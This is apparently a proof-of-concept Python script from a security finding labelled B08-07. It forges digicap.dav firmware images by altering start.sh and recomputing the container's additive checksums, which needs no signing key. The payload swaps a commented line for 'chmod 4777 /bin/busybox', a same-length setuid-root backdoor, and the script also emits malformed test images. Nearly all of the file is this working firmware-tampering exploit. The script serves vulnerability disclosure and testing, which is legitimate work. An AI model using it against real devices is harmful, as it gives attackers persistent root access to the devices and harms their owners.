#!/usr/bin/env python3
"""B08-07 PoC: forge digicap.dav images that differ from the vendor image only by payload bytes and
re-computed additive checksums (no key of any kind is needed).

Usage: forge.py <dav.py dir> <orig digicap.dav> <outdir>
Writes: orig.dav, forged.dav, tampered_stale_sum.dav, badmagic.dav, baddevdes.dav
"""
import struct, sys, hashlib
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from dav import xor_decode, parse, HDR_LEN  # noqa: E402

REPLACED_LINE = b'#/bin/chown -R 744 /home/hik\n'
BACKDOOR_LINE = b'chmod 4777 /bin/busybox'.ljust(len(REPLACED_LINE) - 1) + b'\n'   # setuid-root busybox backdoor, same length


def backdoor(data):
    assert data.count(REPLACED_LINE) == 1 and len(BACKDOOR_LINE) == len(REPLACED_LINE)
    return data.replace(REPLACED_LINE, BACKDOOR_LINE)


def build(dav, tamper=None, fix_table=True, patch_header=None):
    """Re-assemble the container.  tamper(name, data) -> new data (same size)."""
    hdr = bytearray(xor_decode(dav[:HDR_LEN]))
    entries = parse(bytes(hdr))
    body = bytearray()
    for i, (name, size, csum) in enumerate(entries):
        off = HDR_LEN + sum(e[1] for e in entries[:i])
        data = bytes(dav[off:off + size])
        if tamper:
            data = tamper(name, data)
            assert len(data) == size
        new = sum(data) & 0xFFFFFFFF
        if fix_table:
            struct.pack_into('<I', hdr, 0x40 + i * 0x2C + 36 + 4, new)
        body += data
    if patch_header:
        patch_header(hdr)
    struct.pack_into('<I', hdr, 4, sum(hdr[0x0C:HDR_LEN]) & 0xFFFFFFFF)     # header_check_sum
    return xor_decode(bytes(hdr)) + bytes(body)


def main():
    src, out = Path(sys.argv[2]), Path(sys.argv[3])
    out.mkdir(parents=True, exist_ok=True)
    dav = src.read_bytes()
    images = {
        'orig.dav': dav,
        'forged.dav': build(dav, tamper=lambda n, d: backdoor(d) if n == 'start.sh' else d),
        'tampered_stale_sum.dav': build(dav, tamper=lambda n, d: backdoor(d) if n == 'start.sh' else d, fix_table=False),
        'badmagic.dav': build(dav, patch_header=lambda h: h.__setitem__(slice(0, 4), b'SWKX')),
        'baddevdes.dav': build(dav, patch_header=lambda h: h.__setitem__(slice(0x31, 0x36), b'LoreX')),
    }
    for name, blob in images.items():
        (out / name).write_bytes(blob)
        hdr = xor_decode(blob[:HDR_LEN])
        ent = parse(hdr)
        s9 = sum(blob[HDR_LEN + sum(e[1] for e in ent[:9]):][:ent[9][1]]) & 0xFFFFFFFF
        print('%-26s size=%d sha256=%s hdr_sum(stored=%#x calc=%#x) start.sh stored=%#x calc=%#x %s' % (
            name, len(blob), hashlib.sha256(blob).hexdigest()[:16], struct.unpack_from('<I', hdr, 4)[0],
            sum(hdr[0x0C:HDR_LEN]), ent[9][2], s9, 'OK' if s9 == ent[9][2] else 'MISMATCH'))


if __name__ == '__main__':
    main()
